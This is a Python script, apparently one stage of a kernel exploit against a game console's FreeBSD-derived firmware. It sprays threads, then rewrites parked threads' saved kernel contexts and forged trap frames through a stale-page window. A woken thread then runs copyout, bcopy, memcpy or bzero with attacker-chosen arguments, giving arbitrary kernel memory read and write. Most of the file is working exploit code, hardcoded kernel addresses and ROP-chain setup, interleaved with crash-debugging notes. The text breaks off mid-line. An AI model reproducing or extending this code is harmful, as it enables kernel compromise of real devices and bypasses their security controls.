# -*- coding: utf-8 -*-
# fd18.py — 2026-12-19 12:15: THE STACK ROUTE (H3) — a parked thread's saved context, rewritten through the window, calls ONE kernel
#   function with OUR arguments and then continues as if nothing had happened. No descriptor table is needed.
#   What the 13.60 image shows (a guide; 14.10 is black box) — kk.sh dis 0x2529f8 / 0x2578e0 / 0x257a60:
#   * the context switch's restore tail (13.60 0x252329..0x25234c; the small restore routine 0x2528f0 is the same with eax zeroed at
#     the end): loads r15 r14 r13 r12 rbp from the pcb, rsp from pcb_rsp, rbx, rax = pcb_rip, then WRITES pcb_rip at [pcb_rsp] and rets.
#     So the resumed code starts with rsp = pcb_rsp + 8 at pcb_rip, and rax = pcb_rip. In struct pcb (stack page + 0x3a40): r15 +0,
#     r14 +8, r13 +0x10, r12 +0x18, rbp +0x20, rsp +0x28, rbx +0x30, rip +0x38.
#   * the return path ("doreti", 14.22 table 0xffffffff8045f550 = 13.60 0x257920 — the distance from copyout is the same in both):
#       test byte [rsp+0xf0], 3 (the frame's cs: kernel → no signal check, no cli) → mov r8, gs:[0x20] → same test →
#       test dword [rsp+0x88], 8 (clear → no model-specific registers are written) → pop rdi rsi rdx rcx r8 r9 rax rbx rbp r10 r11 r12
#       r13 r14 r15 from [rsp+0 .. 0x70] → test byte [rsp+0xf0], 3 (kernel → no swapgs) → add rsp, 0xe8 → iretq with
#       rip [rsp+0xe8], cs [rsp+0xf0], rflags [rsp+0xf8], rsp [rsp+0x100], ss [rsp+0x108].
#   * the frame is 0x110 bytes; a parked thread's own one lies at +0x3930 (its rip at +0x3a18, its rsp at +0x3a30 — the measured places).
#   So: pcb_rsp := frame − 8, pcb_rip := doreti; the frame carries (rdi, rsi, rdx) = the arguments, rip = the function, cs = 0x20 (kernel
#   code), ss = 0x28, rflags = 2 (interrupts off, as the switch left them), rsp = the thread's own pcb_rsp − 0x120; the function's own
#   ret takes the return path again, which finds a SECOND frame at pcb_rsp − 0x118: it puts the thread at the switch's resume address
#   with rax = that address (what the kernel's own restore leaves there) and rsp = pcb_rsp + 8 — exactly where the thread would have
#   continued. Mode "resume": one frame, straight to the resume point, nothing called. Callee-saved registers are copied from the pcb.
#   The thread is then woken with sigaction(SIGUSR1, a bare ret) + thr_kill (BD.29).
#   Three armings killed the console (12:20, 12:40, 13:50), each read back word for word before the wake. Found on paper:
#     (1) 13:25 — the frame stood at +0x2000, the lowest byte of the thread's kernel stack (an 8 KiB stack in the upper half of the
#         16 KiB page), so the kernel's own write of pcb_rip at [pcb_rsp] went to +0x1ff8: one word BELOW that stack. Now +0x2200.
#     (2) 13:25 — the function was entered with rsp a multiple of 16; the return-from-trap is not a call, and a function that keeps
#         to the ABI expects rsp ≡ 8 (mod 16) at its first instruction. Now pcb_rsp − 0x120.
#     (3) 14:10 — the thread was sent back to the resume point with rax 0. The kernel's own restore leaves rax = the resume address
#         there, and the switch's code tests eax: zero selects the path of a thread that came back through the small restore routine
#         (a new thread's first run: clts; fninit; the function returns 1) — not the path a parked thread resumes on. I had read the
#         test from the small routine's last bytes. rax is the resume address now, and no gadget of the neighbouring firmware is used.
#   Numbers read from the project's table (sysent-names-13.60.csv): 416 sigaction, 433 thr_kill, 203 mlock.
#   Addresses of this firmware family: the 14.22 table's, plus the shift of this boot (fd4.SLIDE) — the four-pointer check ties the
#   14.00 constants to that shift; the 14.22 ↔ 13.60 distances (copyout ↔ doreti, copyout ↔ resumectx) agree within 13 bytes.
#   Rules kept: every pipe write at most 0x800 bytes; no read_memory from JavaScript; nothing changes a mapping's path; MAP_FIXED never.
#   Steps: tspray N                 — N threads, each from its own context with its own id cell and result cell (their ids are all known)
#          pcb PAGES...            — the parked threads' saved contexts, frames and thread structures on those stale pages
#          whoami PAGES...         — which named thread's stack lies on each stale page
#          room                     — the destination buffer, locked and filled with 5a
#          arm PAGES... SRC LEN [FUNCTION]   — the frame and the saved context on each page (function = copyout by default; resume = no call)
#          disarm PAGES...         — the saved context back (the thread resumes normally)
#          signal TID              — the control: the handler and thr_kill(TID) for a thread whose page is not armed
#          wake TID                 — the handler, thr_kill(TID), 0.4 s, the buffer and the thread's own result cell
#          show [N]                 — the buffer
import ast, json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
sys.path.insert(0, '/tmp/v19/work')
import fdlib as L
import fd4
import kwalk

ast.parse(open(__file__, encoding='utf8').read())
say = L.say
STATE = '/tmp/v19/work/fd18-state.json'
SIGACTION, THR_KILL, MLOCK = 416, 433, 203
THR_CREATE = 430                                   # sysent-names-13.60.csv: thr_create 430 (thr_exit 431 is in fdlib's chain)
SIGUSR1 = 16                            # 18:55 — FreeBSD's signal 16 is SIGURG (Linux's SIGUSR1 is 30 here): a plain wake-up, proven on select threads
DORETI, COPYOUT, COPYIN = 0xffffffff8045f550, 0xffffffff80460e00, 0xffffffff80460eb0
BCOPY = 0xffffffff80461810                # the 14.22 table (13.60 0x259be0 − 0x83d0): bcopy(dst, src, len), kernel to kernel, NO fault handler
MEMCPY, BZERO = 0xffffffff80460ce0, 0xffffffff80460c20   # the 14.22 table: memcpy(dst, src, len) forward only; bzero(dst, len) — both kernel to kernel
# 14:40 — read from the 13.60 code: these three check that their range does not lie over the caller's own frame and end in ud2
#   otherwise (a range wholly below rsp or wholly above rbp + 16 is allowed); none of them touches user memory. subyte and fubyte
#   REFUSE a kernel address (cmp rdi, 0x7fffffffffff; ja → EFAULT) and mask it: no use for a kernel write.
FUNCS = dict(doreti=DORETI, copyout=COPYOUT, copyin=COPYIN, bcopy=BCOPY, memcpy=MEMCPY, bzero=BZERO, resume=0, subyte=0xffffffff804614b0)
KARGS = dict(bcopy=(2, 0), memcpy=(2, 0), bzero=(2, 1))     # of (SRC, LEN, DST): the words each kernel call takes as its first two arguments
NANOSLEEP = 240                           # sysent-names-13.60.csv: nanosleep 240 (one pointer argument, the time; a signal ends it)
GETUID, GETEUID, GETGID, GETEGID, GETPID = 24, 25, 47, 43, 20   # the same table
STAGE_AT = 0x2600                         # where bytes for a kernel-to-kernel copy wait: the thread's dead stack, far below its frame
DR_AT, DR_LEN = 0x78, 0x28                # in the pcb (13.60 savectx 0x25280f..): the saved dr0 dr1 dr2 dr3 dr6 — dead slots, zeros
SLEEP_S, SLEEP_NS = 0, 1500000000          # the time every walking thread asks for: a second and a half
NAP_N = 2400                              # wakes a thread has in its chain (an hour), then it leaves by thr_exit
FRAME_AT, PCB_AT, FRAME_LEN = 0x2200, 0x3a40, 0x110     # the frame 0x200 above the stack's lowest byte: the kernel's write at [pcb_rsp]
                                                        # (= frame − 8) must stay inside the thread's own kernel stack (+0x2000..+0x3a40)
# 12:20 — page rc died at the console (CE-108262-9): the frame carried STOCK FreeBSD's kernel selector 0x08. The 13.60 switch code
# (0x390e70: lgdt the private table; mov ds,0x28; mov ss,0x28; push 0x20; retfq) shows this kernel's own: code 0x20, data 0x28.
KCS, KSS, KRFLAGS = 0x20, 0x28, 0x2
XORRET = 0xffffffff8045a660            # "xor eax,eax; ret", the last three bytes of the SMALL restore routine (13.60 0x252a30). NOT USED since
                                       # 14:10: its address on 14.10 is not verified, and zero in eax is the WRONG value at the resume point
FILL = 0x5a


def k(a):
    """an address of the 14.22 table on this boot"""
    return (a + fd4.SLIDE) & 0xffffffffffffffff


def load():
    return json.load(open(STATE)) if os.path.exists(STATE) else {}


def save(st):
    json.dump(st, open(STATE, 'w'), indent=1)


def arm_pokes(base, rbx):
    """ONE copy of the three neighbouring words of a parked thread's saved context: pcb_rsp (+0x28) = the frame − 8, pcb_rbx
    (+0x30) = as it is, pcb_rip (+0x38) = the return path. pcb_rsp and pcb_rip are SIXTEEN bytes apart: on 2026-12-19 at 19:06 one
    copy of the two put the return path's address into pcb_rbx and left pcb_rip alone, and the signalled thread crashed the kernel.
    Nothing may be written above the thread's own slot (its live stack), so no in-between state exists: one copy."""
    return [(PCB_AT + 0x28, struct.pack('<3Q', base + FRAME_AT - 8, rbx, k(DORETI)))]


def disarm_pokes(own, rbx):
    """the saved context as it was: pcb_rsp its own, pcb_rbx as it is, pcb_rip the resume address — ONE copy"""
    return [(PCB_AT + 0x28, struct.pack('<3Q', own, rbx, fd4.RESUME))]


def paper_pokes():
    """no console: both copies on a stand-in saved context, word for word"""
    base, own, rbx = 0xffffff80aae8c000, 0xffffff80aae8f468, 0xffffd23a53417480
    was = bytearray(0x5c0)
    struct.pack_into('<Q', was, 0x20, base + 0x34a0)
    struct.pack_into('<Q', was, 0x28, own)
    struct.pack_into('<Q', was, 0x30, rbx)
    struct.pack_into('<Q', was, 0x38, fd4.RESUME)
    pcb = bytearray(was)
    arm = arm_pokes(base, rbx)
    assert len(arm) == 1 and arm[0][0] == PCB_AT + 0x28 and len(arm[0][1]) == 24, arm
    pcb[0x28:0x40] = arm[0][1]
    assert struct.unpack_from('<3Q', pcb, 0x28) == (base + FRAME_AT - 8, rbx, k(DORETI)), struct.unpack_from('<3Q', pcb, 0x28)
    assert pcb[:0x28] == was[:0x28] and pcb[0x40:] == was[0x40:], 'another word changed'
    say('   arm: ONE copy of 24 bytes at pcb +0x28: rsp %016x, rbx %016x (as it was), rip %016x (the return path)' % struct.unpack_from('<3Q', pcb, 0x28))
    dis = disarm_pokes(own, rbx)
    assert len(dis) == 1 and dis[0][0] == PCB_AT + 0x28 and len(dis[0][1]) == 24, dis
    pcb[0x28:0x40] = dis[0][1]
    assert pcb == was, 'not back as it was'
    say('   disarm: ONE copy of 24 bytes: back as it was, word for word')
    return True


def page_context(p):
    """the top 0x6d0 bytes of stale page p: the parked thread's frame (at +0x3930) and the pcb with the rest of the thread structure"""
    d = L.peek(p, 0x3930, 0x4000 - 0x3930)
    q = struct.unpack('<%dQ' % (len(d) // 8), d[:len(d) // 8 * 8])
    at = lambda off: (off - 0x3930) // 8
    pcb = dict(r15=q[at(PCB_AT)], r14=q[at(PCB_AT + 8)], r13=q[at(PCB_AT + 0x10)], r12=q[at(PCB_AT + 0x18)], rbp=q[at(PCB_AT + 0x20)],
               rsp=q[at(PCB_AT + 0x28)], rbx=q[at(PCB_AT + 0x30)], rip=q[at(PCB_AT + 0x38)])
    frame = dict(rip=q[at(0x3a18)], rflags=q[at(0x3a28)], rsp=q[at(0x3a30)], es=struct.unpack_from('<H', d, 0x8c)[0],        # d begins at +0x3930
                 ds=struct.unpack_from('<H', d, 0x8e)[0], cs=q[0xf0 // 8], ss=q[at(0x3a38)], flags=struct.unpack_from('<I', d, 0x88)[0])
    words = d[0x3a40 - 0x3930:]
    return d, pcb, frame, words


def report(st, mine, want, win, skip=()):
    """what the calls of the armed pages MINE did: a copyout's buffer (saved to a file and printed as words), a kernel copy's
    destination through a window; every line goes to the state's proved list"""
    n = len(st.setdefault('results', []))
    for p, a in [(p, a) for p, a in mine if a['fn'] == 'copyout' and a['len'] and p not in skip]:
        after = L.pieces(st['DST'], a['len'])
        filled = sum(1 for x in after if x != FILL)
        path = '/tmp/v19/work/console/fd18-%s-read%02d.bin' % (L.STAMP, n)
        open(path, 'wb').write(after)
        st['results'].append([p, time.strftime('%H:%M:%S'), a['src'], a['len'], filled, path])
        save(st)
        q = struct.unpack('<%dQ' % (len(after) // 8), after[:len(after) // 8 * 8])
        say('   copyout from %016x (%d bytes): %d bytes are not 5a — %s; saved %s' % (a['src'], a['len'], filled, 'THE THREAD RAN OUR CALL' if filled else 'the buffer did not change', path))
        for i in range(0, min(len(q), 0x40), 2):
            say('   +%04x  %016x %016x' % (8 * i, q[i], q[i + 1] if i + 1 < len(q) else 0))
        if p in want:
            same = sum(1 for x, y in zip(want[p], after) if x == y)
            say('   the source is on the thread\'s own page +%#x: %d of %d bytes equal the window\'s — %s' % (
                a['src'] & 0x3fff, a['len'], same, 'THE SAME BYTES: read out of kernel memory by a parked thread' if same == a['len'] else 'NOT the same'))
        st.setdefault('proved', []).append([p, 'copyout', a['src'], a['len'], filled, time.strftime('%H:%M:%S')])
        save(st)
    for p, a in [(p, a) for p, a in mine if a['fn'] in KARGS and a['len'] and p not in skip]:
        if p not in win:
            say('   %s to %016x (%d bytes): the thread ran it and the page lives; the destination has no window' % (a['fn'], a['dst'], a['len']))
            st.setdefault('proved', []).append([p, a['fn'], a['dst'], a['len'], None, time.strftime('%H:%M:%S')])
            save(st)
            continue
        pw_d, was, expect = win[p]
        got = L.peek(pw_d, a['dst'] & 0x3fff, a['len'])
        ok = got == expect and was != expect
        say('   %s from %016x to %016x (%d bytes), the destination on page %d +%#x: before %s; after %s — %s' % (
            a['fn'], a['src'], a['dst'], a['len'], pw_d, a['dst'] & 0x3fff, was[:24].hex(), got[:24].hex(),
            ('THE COPIED BYTES ARE THERE: written into kernel memory by a parked thread, by the kernel\'s own ' + a['fn']) if ok else 'NOT the expected bytes'))
        st.setdefault('proved', []).append([p, a['fn'], a['dst'], a['len'], ok, time.strftime('%H:%M:%S')])
        save(st)


def before(st, mine):
    """the bytes the check will need, taken BEFORE the wake: a copyout's source when it lies on the thread's own page; a kernel
    copy's destination (to tell a change) and what the call must put there (the source's bytes when they lie on a page with a
    window; zeros for bzero)"""
    want = {p: L.peek(p, a['src'] & 0x3fff, a['len']) for p, a in mine if a['fn'] == 'copyout' and a['len'] and (a['src'] & ~0x3fff) == a['base']}
    bases = {int(q): v['base'] for q, v in st.get('named', {}).items()}
    win = {}
    for p, a in mine:
        if a['fn'] in KARGS and a['len']:
            pw_d = next((x for x, b in bases.items() if (a['dst'] & ~0x3fff) == b), None)
            pw_s = next((x for x, b in bases.items() if (a['src'] & ~0x3fff) == b), None) if a['fn'] != 'bzero' else None
            if pw_d is not None:
                win[p] = (pw_d, L.peek(pw_d, a['dst'] & 0x3fff, a['len']), L.peek(pw_s, a['src'] & 0x3fff, a['len']) if pw_s is not None else bytes(a['len']))
    return want, win


def main():
    step = sys.argv[1] if len(sys.argv) > 1 else ''
    st = load()
    say('fd18.py %s %s %s' % (time.strftime('%H:%M:%S'), step, ' '.join(sys.argv[2:])))
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    say('page %s, run %s; %s polls, %s commands' % (ping.get('tag'), ping.get('run'), ping.get('polls'), ping.get('done')))
    if ping.get('run') != st.get('run'):
        st = {'run': ping.get('run'), 'slide': fd4.SLIDE, 'armed': {}}
        save(st)
    assert st['slide'] == fd4.SLIDE, 'the state is from another boot'
    g = L.gadgets()

    if step == 'pcb':
        pages = [int(x, 0) for x in sys.argv[2:]]
        vals = {}
        for p in pages:
            d, pcb, fr, words = page_context(p)
            base = pcb['rbp'] & ~0x3fff
            say('page %d: pcb r15 %016x r14 %016x r13 %016x r12 %016x rbp %016x rsp %016x rbx %016x rip %016x' % (
                p, pcb['r15'], pcb['r14'], pcb['r13'], pcb['r12'], pcb['rbp'], pcb['rsp'], pcb['rbx'], pcb['rip']))
            say('   the thread\'s page is %016x (rbp − %#x; rsp − %#x, rsp mod 16 = %d); rip is the switch\'s resume address: %s' % (
                base, pcb['rbp'] & 0x3fff, pcb['rsp'] & 0x3fff, pcb['rsp'] & 15, 'YES' if pcb['rip'] == fd4.RESUME else 'NO (%016x)' % fd4.RESUME))
            say('   its own frame: rip %016x (wrapper + 5 = %016x) rflags %016x rsp %016x cs %x ss %x es %x ds %x flags %x; the slot at pcb_rsp holds %016x' % (
                fr['rip'], g['wrap'] + 5, fr['rflags'], fr['rsp'], fr['cs'], fr['ss'], fr['es'], fr['ds'], fr['flags'],
                struct.unpack_from('<Q', d, (pcb['rsp'] & 0x3fff) - 0x3930)[0] if 0x3930 <= (pcb['rsp'] & 0x3fff) - 0x3930 <= len(d) - 8 else -1))
            vals[p] = words
        # the thread id: small distinct numbers at one offset of every thread structure
        found = []
        for off in range(0, len(words) - 7, 4):
            v = [struct.unpack_from('<Q', words, off)[0] for words in vals.values()]
            if all(1000 <= x < 10000000 for x in v) and len(set(v)) == len(v):
                found.append((PCB_AT + off, v))
        for off, v in found:
            say('   thread id candidates at pcb+%#x: %s' % (off, v))
        st.setdefault('pages', {}).update({str(p): dict(base=page_context(p)[1]['rbp'] & ~0x3fff) for p in pages})
        save(st)
        say('doreti %016x  copyout %016x  copyin %016x  (this boot)' % (k(DORETI), k(COPYOUT), k(COPYIN)))
    elif step == 'room':
        R = int(kwalk.real_send(dict(c=[], mm=[0x2000]), 'the room of the buffer', 40.0)['ma'], 16)
        DST, LEN = R + 0x1000, 0x1000
        L.write_mem(DST, bytes([FILL]) * LEN, 'the buffer, filled')
        r, _ = L.call([(MLOCK, [DST, LEN], 'e')], 'mlock the buffer')
        was_b = L.pieces(DST, 0x40)
        st.update(R=R, DST=DST, LEN=LEN, SA=R + 0x100)
        save(st)
        say('the buffer is at %x (%d bytes); mlock → %s; its first bytes %s' % (DST, LEN, r[0], was_b[:16].hex()))
    elif step == 'tspray':
        """12:57 — count threads, EACH from its own context with its own thread-id cell and its own result cell, so that every thread's
        number is known and every landed stack page can be named (the thread's kernel frame holds its own user stack pointer).
        18:55 — THE PROVEN THREAD AGAIN: a select that only a signal ends; it runs what was armed, comes back to its chain, stores
        what its call ended with in its cell and leaves by thr_exit (one call a thread). Stacks 0x1000 apart, every one inside the
        room (the signal frame of a woken thread goes below its stack pointer). contexts at R + i·0x600; thread-id cells at
        R + 0x20000 + 8i; result cells at R + 0x21000 + 8i; a stack each at R + 0x30000 + i·0x1000."""
        n = int(sys.argv[2], 0)
        assert 1 <= n <= 48
        R = int(kwalk.real_send(dict(c=[], mm=[0x80000]), 'the room of the named threads', 40.0)['ma'], 16)
        CTX, TIDS, CELLS, STACKS = R, R + 0x20000, R + 0x21000, R + 0x30000
        th = st.setdefault('threads', {})
        base_key = len(th)                         # 2026-12-20: repeatable batches; each batch has its own fresh room R
        for j in range(n):
            i = j
            s = STACKS + i * 0x1000 + 0x1000 - 64
            L.write_mem(CTX + i * 0x600, L.thread_context(CELLS + 8 * i, s, g['wrap']), 'the context of thread %d' % i)
            L.write_mem(s, L.child_chain(s, g), 'the chain of thread %d' % i)
            th[str(base_key + j)] = dict(i=i, ctx=CTX + i * 0x600, tid=0, cell=CELLS + 8 * i, start=s, rsp0=s, room=R)
        made, bad = 0, -1
        for b0 in range(0, n, 12):                   # 13:49 — not "k": that is the name of the address function of this file
            m = min(12, n - b0)
            out, _ = L.call([(THR_CREATE, [CTX + (b0 + j) * 0x600, TIDS + 8 * (b0 + j), 0, 0, 0, 0], 'e') for j in range(m)],
                            'thr_create, %d named threads' % m)
            for j in range(m):
                if out[j] == 0:
                    made += 1
                elif bad < 0:
                    bad = base_key + b0 + j
        time.sleep(0.3)
        tids = struct.unpack('<%dQ' % n, L.pieces(TIDS, 8 * n))
        for j in range(n):
            th[str(base_key + j)]['tid'] = tids[j]
        st.update(R=R, last_room=R)
        save(st)
        say('%d of %d threads made (first refusal at %s); ids: %s' % (made, n, bad, ['%d:%d' % (base_key + j, tids[j]) for j in range(n)]))
    elif step == 'nspray':
        """NOT USED (two pages died: 18:36, 18:50) — 18:50 — THE THREADS WAKE ON THEIR OWN: every thread asks nanosleep for the same time and walks ONE
        chain that is only read (three words a wake: pop_rax, 240, the call), NAP_N times, then thr_exit. No signal, no pivot, no
        cell: a page is woken by waiting for its next sleep to run out. contexts at R + i·0x600; thread-id cells at R + 0x20000 + 8i;
        the time at R + 0x20080; the chain at R + 0x21000."""
        n = int(sys.argv[2], 0)
        assert 1 <= n <= 48
        R = int(kwalk.real_send(dict(c=[], mm=[0x40000]), 'the room of the named threads', 40.0)['ma'], 16)
        CTX, TIDS, TIME, CHAIN = R, R + 0x20000, R + 0x20080, R + 0x21000
        line = L.child_line(NANOSLEEP, NAP_N, g['wrap'], g['pop_rax'])
        assert 0x21000 + len(line) <= 0x40000, 'the chain does not fit the room'
        L.write_mem(TIME, struct.pack('<qQ', SLEEP_S, SLEEP_NS), 'the time every thread asks for')
        L.write_mem(CHAIN, line, 'the chain every thread walks')
        assert L.pieces(CHAIN, 0x40) == line[:0x40] and L.pieces(CHAIN + len(line) - 0x18, 0x18) == line[-0x18:], 'the chain is not in memory as built'
        th = st.setdefault('threads', {})
        base_i = max([t['i'] for t in th.values()] + [-1]) + 1
        assert base_i + n <= 48, 'the room holds 48 threads'
        for j in range(n):
            i = base_i + j
            L.write_mem(CTX + i * 0x600, L.thread_context(TIME, CHAIN, g['wrap'], nr=NANOSLEEP), 'the context of thread %d' % i)
            th[str(i)] = dict(i=i, ctx=CTX + i * 0x600, tid=0)
        made, bad = 0, -1
        for b0 in range(0, n, 12):                   # 13:49 — not "k": that is the name of the address function of this file
            m = min(12, n - b0)
            out, _ = L.call([(THR_CREATE, [CTX + (base_i + b0 + j) * 0x600, TIDS + 8 * (base_i + b0 + j), 0, 0, 0, 0], 'e') for j in range(m)],
                            'thr_create, %d named threads' % m)
            for j in range(m):
                if out[j] == 0:
                    made += 1
                elif bad < 0:
                    bad = base_i + b0 + j
        time.sleep(0.3)
        tids = struct.unpack('<%dQ' % n, L.pieces(TIDS + 8 * base_i, 8 * n))
        for j in range(n):
            th[str(base_i + j)]['tid'] = tids[j]
        st.update(R=R, TIME=TIME, CHAIN=CHAIN, NAP=NAP_N)
        save(st)
        say('%d of %d threads made (first refusal at %s); ids: %s' % (made, n, bad, ['%d:%d' % (base_i + j, tids[j]) for j in range(n)]))
    elif step == 'whoami':
        """name the threads whose stacks lie on these stale pages: by the user stack pointer in each kernel frame (a select thread's
        is its chain's start; a nanosleep thread's lies inside the chain they all walk)"""
        import json as _j
        pages = [int(x, 0) for x in sys.argv[2:]] or json.load(open('/tmp/v19/work/fd16-state.json'))['stack_pages']   # none named: fd16's scan's
        th = st['threads']
        by_start = {t.get('rsp0', t['start']): t for t in th.values()}
        for p in pages:
            d, pcb, fr, words = page_context(p)
            t = by_start.get(fr['rsp'])
            at = fr['rsp'] - st['CHAIN'] if st.get('CHAIN') else -1
            wk = at // 24 if 0 <= at < 24 * NAP_N else None
            who = ('thread %d, id %d, cell %x' % (t['i'], t['tid'], t['cell']) if t else
                   ('one of the walking threads, at its wake %d of %d' % (wk, NAP_N) if wk is not None else 'NOT one of the named threads'))
            say('page %d: %s (kernel page %016x, resume address %s)' % (p, who, pcb['rbp'] & ~0x3fff, 'YES' if pcb['rip'] == fd4.RESUME else 'NO'))
            if t or wk is not None:
                st.setdefault('named', {})[str(p)] = dict(i=t['i'] if t else None, tid=t['tid'] if t else None, cell=t['cell'] if t else None,
                                                          base=pcb['rbp'] & ~0x3fff, rsp=pcb['rsp'])
                save(st)
    elif step == 'arm':
        pages = [int(x, 0) for x in sys.argv[2].split(',')]
        src, ln = int(sys.argv[3], 0), int(sys.argv[4], 0)
        mode = sys.argv[5] if len(sys.argv) > 5 else 'copyout'      # 13:50 — the name is kept apart from the address: "resume" has no address
        fn = FUNCS[mode]                                              # (13:49:32 — the first arming of this page took the call branch and
        assert mode == 'resume' or k(fn) >= 0xffffffff80000000, 'the address of %s is not a kernel address' % mode   # wrote the bare shift as the call's target; it was disarmed before any wake)
        dst = int(sys.argv[6], 0) if len(sys.argv) > 6 else st.get('DST')   # the second argument: the buffer, or a kernel address for copyin (6th word)
        assert dst, 'step room first'
        assert 0 <= ln <= 0x1000
        if mode in KARGS:                  # 14:45 — the kernel's kernel-to-kernel calls take the destination first: bcopy(dst, src, len),
            vals = [src, ln, dst]          # memcpy(dst, src, len), bzero(dst, len)
            a0, a1 = vals[KARGS[mode][0]], vals[KARGS[mode][1]]
            assert dst >= 0xffff800000000000 and (mode == 'bzero' or src >= 0xffff800000000000), '%s: kernel addresses only' % mode
        else:
            a0, a1 = src, dst
        if mode == 'copyout' and ln:        # the buffer is filled again, so that what the call wrote is told from what was there
            L.write_mem(dst, bytes([FILL]) * ln, 'the buffer, filled again')
        for p in pages:
            d, pcb, fr, words = page_context(p)
            base = pcb['rbp'] & ~0x3fff
            assert pcb['rip'] == fd4.RESUME and (pcb['rsp'] & ~0x3fff) == base and (pcb['rsp'] & 0x3fff) > FRAME_AT + FRAME_LEN + 0x1000, 'page %d is not a parked thread of this boot: %s' % (p, pcb)   # 14:58 — the parked call's alignment is not presumed
            own, own_off = pcb['rsp'], pcb['rsp'] & 0x3fff          # the thread's own pcb_rsp (select +0x3468, poll +0x34f8), kept for disarm
            pcb_was = dict(pcb)                                      # 19:12 — what the eight words of the saved context were, compared after the copies
            two = struct.unpack('<2Q', L.peek(p, own_off, 16))      # [pcb_rsp] is the return-address slot; [pcb_rsp + 8] is the thread's live stack
            say('   page %d: at pcb_rsp (%016x): %016x; above it (the thread\'s own, never written): %016x' % (p, own, two[0], two[1]))
            if two[0] != fd4.RESUME:
                L.poke(p, own_off, struct.pack('<Q', fd4.RESUME))    # the resume point (the return address savectx took)

            def frame(regs, rip, rsp):
                """a trap frame as the return path reads it: 15 registers, the frame flag, the two data selectors of the thread's own
                frame (not loaded on the kernel path), and the five words the return-from-trap takes"""
                f = bytearray(FRAME_LEN)
                for i, x in enumerate(regs):
                    struct.pack_into('<Q', f, 8 * i, x)
                struct.pack_into('<I', f, 0x88, 1)                   # TF_HASFRAME; bit 3 clear: no model-specific registers
                struct.pack_into('<H', f, 0x8c, fr['es'])
                struct.pack_into('<H', f, 0x8e, fr['ds'])
                struct.pack_into('<Q', f, 0xe8, rip)
                struct.pack_into('<Q', f, 0xf0, KCS)
                struct.pack_into('<Q', f, 0xf8, KRFLAGS)
                struct.pack_into('<Q', f, 0x100, rsp)
                struct.pack_into('<Q', f, 0x108, KSS)
                return bytes(f)
            # 14:10 — THE WAY BACK. The switch's resume point (13.60 0x390f76) tests eax right after the context save returns:
            #   eax != 0 → the common path (the context switch routine, then the accounting; the function returns its flags argument);
            #   eax == 0 → "call the reset routine (clts; fninit), return 1" — the path of a thread that comes back through the SMALL
            #   restore routine (its last three bytes are "xor eax,eax; ret"), a new thread's first run. The kernel's own context switch
            #   (13.60 0x252344: mov rax,[pcb+0x38]; mov [rsp],rax; ret — no zeroing) leaves rax = the resume address, so a parked
            #   thread that is resumed normally arrives there with eax != 0. Three armings delivered rax 0 (12:20, 12:40, 13:50) and
            #   the console died each time at the wake: this is why, on paper. So rax at the resume point is made the resume address,
            #   and no gadget of the neighbouring firmware is used any more.
            # the register order of the frame is the return path's loads: rdi rsi rdx rcx r8 r9 RAX rbx rbp r10 r11 r12 r13 r14 r15
            back = [0, 0, 0, 0, 0, 0, fd4.RESUME, pcb['rbx'], pcb['rbp'], 0, 0, pcb['r12'], pcb['r13'], pcb['r14'], pcb['r15']]
            if mode == 'resume':
                # THE MECHANISM ALONE: the return path jumps straight back to the switch's resume point with rax = the resume address,
                # the stack pointer the thread would have had (pcb_rsp + 8) and the callee-saved registers of the pcb. Nothing is called.
                L.poke(p, FRAME_AT, frame(back, fd4.RESUME, own + 8))
                R2 = None
            else:
                # the function is ENTERED by the return from the trap, not by a call: its stack pointer is own − 0x120 (8 mod 16, as
                # after a call; its own pushes go down from there, away from everything). Its ret takes [own − 0x120] = the return path
                # again, which finds a SECOND frame at own − 0x118: that one puts the thread at the resume point with rax = the resume
                # address (the function's own return value never gets there) and rsp = pcb_rsp + 8.
                R2 = (own & ~15) - 0x110             # 14:58 — the thread's own rsp rounded down to sixteen, less the frame: the same
                assert (R2 & 15) == 0 and (R2 - 8) & 15 == 8 and R2 + FRAME_LEN <= own and R2 - 8 > FRAME_AT + FRAME_LEN + 0x400   # +0x3468 − 0x118 for a select thread
                L.poke(p, FRAME_AT, frame([a0, a1, ln if mode != 'bzero' else 0, 0, 0, 0, 0, pcb['rbx'], pcb['rbp'], 0, 0, pcb['r12'], pcb['r13'], pcb['r14'], pcb['r15']], k(fn), R2 - 8))
                L.poke(p, R2 & 0x3fff, frame(back, fd4.RESUME, own + 8))
                L.poke(p, (R2 & 0x3fff) - 8, struct.pack('<Q', k(DORETI)))
            # the kernel's restore (13.60 0x25233c: rsp = pcb_rsp; rax = pcb_rip; mov [rsp],rax; ret): the resumed code starts at pcb_rip
            # with rsp = pcb_rsp + 8. So pcb_rip is the return path and pcb_rsp the frame − 8: it is entered with rsp AT the frame. The
            # kernel's own write lands at the frame − 8, inside the thread's stack (the stack is +0x2000..+0x3a40)
            L.poke(p, FRAME_AT - 8, struct.pack('<Q', k(DORETI)))
            # 19:14 — NOTHING goes above the thread's own slot: from own + 8 up to its frame (+0x3930) is the live stack of the call
            # chain it is parked in. So there is no harmless state between its own rsp and the armed one: ONE copy of the three words.
            # 19:06 — the two words are SIXTEEN bytes apart (rsp +0x28, rbx +0x30, rip +0x38): one copy of both put the return
            # path's address into pcb_rbx and left pcb_rip alone; the thread resumed with its stack pointer 0x1270 lower and the
            # kernel died (the console's third crash). ONE copy of rsp, rbx, rip now, rbx as it is: arm_pokes.
            for off, b in arm_pokes(base, pcb['rbx']):
                L.poke(p, off, b)
            d, pcb, fr, words = page_context(p)
            say('   read back: rsp %016x rip %016x rbx %016x rbp %016x r13 %016x' % (pcb['rsp'], pcb['rip'], pcb['rbx'], pcb['rbp'], pcb['r13']))
            moved = [x for x in pcb if x not in ('rsp', 'rip') and pcb[x] != pcb_was[x]]
            assert not moved, 'page %d: other words of the saved context changed: %s — nothing is written into the state' % (p, moved)
            assert pcb['rsp'] == base + FRAME_AT - 8 and pcb['rip'] == k(DORETI), (
                'page %d: NOT ARMED ANY MORE (the thread woke meanwhile): rsp %016x rip %016x — nothing is written into the state; arm again' % (p, pcb['rsp'], pcb['rip']))
            say('   ARMED AS WRITTEN')
            f1 = L.peek(p, FRAME_AT, FRAME_LEN)
            say('   the frame: cs %x ss %x rip %016x rax %016x rsp %016x rflags %x' % (struct.unpack_from('<Q', f1, 0xf0)[0], struct.unpack_from('<Q', f1, 0x108)[0], struct.unpack_from('<Q', f1, 0xe8)[0],
